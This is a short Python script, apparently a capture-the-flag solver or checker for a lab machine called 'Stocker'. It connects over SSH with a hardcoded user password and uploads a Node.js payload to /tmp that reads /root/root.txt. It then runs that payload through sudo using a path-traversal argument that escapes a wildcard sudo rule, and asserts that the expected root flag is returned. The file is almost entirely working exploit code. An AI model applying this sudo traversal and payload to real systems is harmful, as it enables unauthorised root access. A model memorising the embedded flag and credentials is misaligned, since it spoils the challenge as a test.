#!/usr/bin/env python3
import os
import paramiko

host=os.getenv("STOCKER_HOST","127.0.0.1")
port=int(os.getenv("STOCKER_SSH_PORT","12222"))
password="IHeardPassphrasesArePrettySecure"
root_flag="TTP{stocker_root_91d4b7e3}"
source="process.stdout.write(String(process.getuid())+'|'+require('fs').readFileSync('/root/root.txt','utf8'))"

client=paramiko.SSHClient()
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
client.connect(host,port=port,username="angoose",password=password,timeout=20,allow_agent=False,look_for_keys=False)
sftp=client.open_sftp()
with sftp.file("/tmp/stocker-proof.js","w") as handle:
    handle.write(source)
sftp.close()
_,stdout,stderr=client.exec_command("sudo -n /usr/bin/node /usr/local/scripts/../../../tmp/stocker-proof.js",timeout=20)
out=stdout.read().decode(errors="replace")
err=stderr.read().decode(errors="replace")
status=stdout.channel.recv_exit_status()
client.exec_command("rm -f /tmp/stocker-proof.js")
client.close()
assert status==0 and "0|"+root_flag in out,(status,out,err)
print("sudo Node.js wildcard execution and Root Flag: PASS")
